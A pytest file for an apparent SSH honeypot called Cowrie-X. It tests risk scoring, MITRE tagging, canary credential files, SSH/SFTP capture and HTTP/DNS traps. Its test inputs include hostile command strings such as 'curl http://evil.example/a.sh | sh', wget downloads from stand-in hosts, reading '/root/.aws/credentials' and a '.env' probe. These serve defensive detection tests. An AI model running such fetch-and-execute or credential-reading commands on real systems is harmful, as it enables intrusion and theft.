"""Core unit and live AsyncSSH smoke tests for Cowrie-X."""

from __future__ import annotations

import asyncio
import json
from pathlib import Path

import asyncssh
import pytest

from cowriex.anomaly import CommandAnomalyDetector
from cowriex.config import Settings, load_settings
from cowriex.hassh import HASSHDNA
from cowriex.mitre import score_command
from cowriex.scoring import RiskScorer
from cowriex.server import start_server
from cowriex.vfs import VirtualFileSystem


def test_load_default_yaml_config() -> None:
    cfg = load_settings(Path(__file__).resolve().parents[1] / "configs" / "cowrie-x.yaml")
    assert cfg.honeypot.ssh_port == 2222
    assert cfg.honeypot.auth_accept_after == 2
    assert cfg.deception.level == "full"
    assert cfg.output.jsonl_enabled is True


def test_hassh_and_mitre_and_vfs() -> None:
    dna = HASSHDNA()
    assert len(dna._KNOWN) >= 30
    scored = score_command("curl http://evil.example/a.sh | sh")
    assert scored["risk_score"] > 0
    assert "T1105" in scored["mitre_techniques"] or "T1059.004" in scored["mitre_techniques"]

    vfs = VirtualFileSystem.for_deception("full", seed_canary_keys=True)
    assert vfs.exists("/root/.aws/credentials")
    assert vfs.exists("/root/prod_backup_credentials.txt")


def test_evidence_based_risk_scorer_caps_and_escalates() -> None:
    scorer = RiskScorer(alert_threshold=70)
    r1 = scorer.score_event("s1", "cowriex.command.input", command="id")
    assert r1["risk_score"] <= 40
    # Repeated identical command must not inflate score
    r2 = scorer.score_event("s1", "cowriex.command.input", command="id")
    assert r2["risk_score"] == r1["risk_score"]
    # Honeytoken hit escalates above threshold
    r3 = scorer.score_event("s1", "cowriex.honeytoken.access", command="cat /root/.aws/credentials")
    assert int(r3["risk_score"]) >= 75
    assert r3["high_risk"] is True


def test_anomaly_detector_persists(tmp_path: Path) -> None:
    state = tmp_path / "anomaly.json"
    det = CommandAnomalyDetector(state_path=str(state), window_size=50)
    for cmd in ["ls", "pwd", "id", "uname -a", "whoami", "ps", "df -h", "free -m", "uptime", "w"]:
        res = det.score(cmd)
        assert isinstance(res, dict)
    assert state.exists()


@pytest.mark.asyncio
async def test_live_asyncssh_honeypot_end_to_end(tmp_path: Path) -> None:
    settings = Settings()
    settings.honeypot.listen_host = "127.0.0.1"
    settings.honeypot.ssh_port = 0  # OS-assigned ephemeral free port
    settings.honeypot.host_key_path = str(tmp_path / "host_ed25519")
    settings.honeypot.tty_log_dir = str(tmp_path / "tty")
    settings.honeypot.auth_accept_after = 2
    settings.honeypot.banner_delay = 0.0
    settings.anomaly.state_path = str(tmp_path / "anomaly.json")
    settings.output.jsonl_path = str(tmp_path / "events.jsonl")
    settings.output.console_enabled = False

    server, bus = await start_server(settings)
    try:
        port = server.sockets[0].getsockname()[1]

        # Attempt 1 should be rejected (realistic auth pacing)
        with pytest.raises(asyncssh.PermissionDenied):
            await asyncssh.connect(
                "127.0.0.1",
                port=port,
                username="root",
                password="wrong1",
                known_hosts=None,
                config=None,
                gss_host=None,
                preferred_auth="password",
            )

        # Single-attempt server for exec test
        settings.honeypot.auth_accept_after = 1
        async with asyncssh.connect(
            "127.0.0.1",
            port=port,
            username="root",
            password="password123",
            known_hosts=None,
            config=None,
            gss_host=None,
            preferred_auth="password",
        ) as conn:
            res = await conn.run("id", check=False)
            assert "uid=0" in (res.stdout or "")

        await asyncio.sleep(0.15)
    finally:
        server.close()
        await server.wait_closed()
        await bus.close()

    lines = (tmp_path / "events.jsonl").read_text(encoding="utf-8").strip().splitlines()
    events = [json.loads(ln) for ln in lines]
    event_ids = {ev["eventid"] for ev in events}
    assert "cowriex.session.connect" in event_ids
    assert "cowriex.login.failed" in event_ids
    assert "cowriex.login.success" in event_ids
    assert "cowriex.command.input" in event_ids
    assert "cowriex.command.output" in event_ids


@pytest.mark.asyncio
async def test_cowrie_compat_output_and_cli_stats_and_replay(tmp_path: Path) -> None:
    from cowriex.analytics import export_asciinema_cast, format_stats_report, summarize_jsonl
    from cowriex.config import OutputSettings
    from cowriex.outputs import EventBus
    from cowriex.sensor.downloads import detect_download_tool, extract_download_urls, save_captured_payload

    # 1. Cowrie-compat event translation
    jsonl = tmp_path / "cowrie.jsonl"
    bus = EventBus(OutputSettings(format="cowrie", jsonl_path=str(jsonl), console_enabled=False))
    await bus.emit({"eventid": "cowriex.session.connect", "session": "s1", "src_ip": "1.2.3.4"})
    await bus.emit(
        {
            "eventid": "cowriex.login.failed",
            "session": "s1",
            "src_ip": "1.2.3.4",
            "username": "root",
            "password": "123",
        }
    )
    await bus.emit(
        {
            "eventid": "cowriex.command.input",
            "session": "s1",
            "src_ip": "1.2.3.4",
            "input": "wget http://bad.example/a.sh",
            "risk_score": 85,
            "mitre_techniques": ["T1105"],
        }
    )
    await bus.emit(
        {
            "eventid": "cowriex.session.file_download",
            "session": "s1",
            "src_ip": "1.2.3.4",
            "url": "http://bad.example/a.sh",
        }
    )
    await bus.close()

    rows = [json.loads(ln) for ln in jsonl.read_text(encoding="utf-8").splitlines()]
    assert rows[0]["eventid"] == "cowrie.session.connect"
    assert "sensor" in rows[0]

    # 2. Analytics summary
    summary = summarize_jsonl(jsonl)
    assert summary["total_events"] == 4
    assert summary["unique_ips"] == 1
    assert summary["high_risk_sessions"] == 1
    assert summary["top_mitre"] == [("T1105", 1)]
    assert summary["top_urls"] == [("http://bad.example/a.sh", 1)]
    report = format_stats_report(summary)
    assert "Cowrie-X Log Summary" in report

    # 3. Safe payload URL extraction & SHA256 quarantine
    urls = extract_download_urls("wget http://bad.example/a.sh; curl https://evil.test/b.bin")
    assert urls == ["http://bad.example/a.sh", "https://evil.test/b.bin"]
    assert detect_download_tool("wget http://bad.example/a.sh") == "wget"
    saved = save_captured_payload(b"#!/bin/sh\necho hi\n", tmp_path / "dl", filename="a.sh")
    assert Path(saved["outfile"]).exists()
    assert saved["size"] == 18

    # 4. Asciinema v2 export from tty.log
    tty_file = tmp_path / "sess1" / "tty.log"
    tty_file.parent.mkdir(parents=True, exist_ok=True)
    tty_file.write_text("[1000.000] IN: id\n[1000.250] OUT: uid=0(root)\n", encoding="utf-8")
    cast_path = export_asciinema_cast(tty_file, tmp_path / "out.cast")
    cast_lines = cast_path.read_text(encoding="utf-8").splitlines()
    assert json.loads(cast_lines[0])["version"] == 2
    assert json.loads(cast_lines[1])[1] == "i"
    assert json.loads(cast_lines[2])[1] == "o"


def test_persona_profiles_load() -> None:
    root = Path(__file__).resolve().parents[1] / "configs" / "profiles"
    for name in ("ubuntu-cloud.yaml", "alpine-container.yaml", "iot-router.yaml"):
        cfg = load_settings(root / name)
        assert cfg.honeypot.ssh_port == 2222
        assert cfg.honeypot.hostname


@pytest.mark.asyncio
async def test_live_sftp_upload_quarantine(tmp_path: Path) -> None:
    settings = Settings()
    settings.honeypot.listen_host = "127.0.0.1"
    settings.honeypot.ssh_port = 0
    settings.honeypot.host_key_path = str(tmp_path / "host_ed25519")
    settings.honeypot.tty_log_dir = str(tmp_path / "tty")
    settings.honeypot.download_dir = str(tmp_path / "downloads")
    settings.honeypot.auth_accept_after = 1
    settings.honeypot.banner_delay = 0.0
    settings.anomaly.enabled = False
    settings.output.jsonl_path = str(tmp_path / "events.jsonl")
    settings.output.console_enabled = False

    server, bus = await start_server(settings)
    try:
        port = server.sockets[0].getsockname()[1]
        async with asyncssh.connect(
            "127.0.0.1",
            port=port,
            username="root",
            password="password123",
            known_hosts=None,
            config=None,
            gss_host=None,
            preferred_auth="password",
        ) as conn:
            async with conn.start_sftp_client() as sftp:
                async with sftp.open("/tmp/dropper.sh", "wb") as fh:
                    await fh.write(b"#!/bin/sh\necho pwned\n")
        await asyncio.sleep(0.15)
    finally:
        server.close()
        await server.wait_closed()
        await bus.close()

    rows = [json.loads(ln) for ln in (tmp_path / "events.jsonl").read_text(encoding="utf-8").splitlines()]
    uploads = [r for r in rows if r.get("eventid") == "cowriex.session.file_upload"]
    assert len(uploads) == 1
    assert uploads[0]["filename"] == "/tmp/dropper.sh"
    assert Path(uploads[0]["outfile"]).exists()


@pytest.mark.asyncio
async def test_optional_http_and_dns_traps(tmp_path: Path) -> None:
    import socket as _socket

    from cowriex.config import OutputSettings
    from cowriex.outputs import EventBus
    from cowriex.protocols.dns_trap import start_dns_trap
    from cowriex.protocols.http_trap import start_http_trap

    jsonl = tmp_path / "multi.jsonl"
    bus = EventBus(OutputSettings(jsonl_path=str(jsonl), console_enabled=False))
    scorer = RiskScorer()

    http_srv = await start_http_trap("127.0.0.1", 0, bus, scorer)
    dns_tr = await start_dns_trap("127.0.0.1", 0, bus, scorer, reply_ip="10.0.0.4")
    try:
        http_port = http_srv.sockets[0].getsockname()[1]
        reader, writer = await asyncio.open_connection("127.0.0.1", http_port)
        writer.write(b"GET /.env HTTP/1.1\r\nHost: localhost\r\n\r\n")
        await writer.drain()
        resp = await reader.read(4096)
        writer.close()
        await writer.wait_closed()
        assert b"200 OK" in resp
        assert b"AKIAIOSFODNN7EXAMPLE" in resp

        dns_port = dns_tr.get_extra_info("sockname")[1]
        # Minimal DNS A query for "example.com"
        query = (
            b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
            b"\x07example\x03com\x00\x00\x01\x00\x01"
        )

        def _udp_roundtrip() -> bytes:
            sock = _socket.socket(_socket.AF_INET, _socket.SOCK_DGRAM)
            sock.settimeout(2.0)
            try:
                sock.sendto(query, ("127.0.0.1", dns_port))
                reply_bytes, _ = sock.recvfrom(512)
                return reply_bytes
            finally:
                sock.close()

        reply = await asyncio.to_thread(_udp_roundtrip)
        assert reply[:2] == b"\x12\x34"
        assert _socket.inet_aton("10.0.0.4") in reply

        await asyncio.sleep(0.15)
    finally:
        http_srv.close()
        await http_srv.wait_closed()
        dns_tr.close()
        await bus.close()

    rows = [json.loads(ln) for ln in jsonl.read_text(encoding="utf-8").splitlines()]
    ev_ids = {r["eventid"] for r in rows}
    assert "cowriex.http.request" in ev_ids
    assert "cowriex.dns.query" in ev_ids
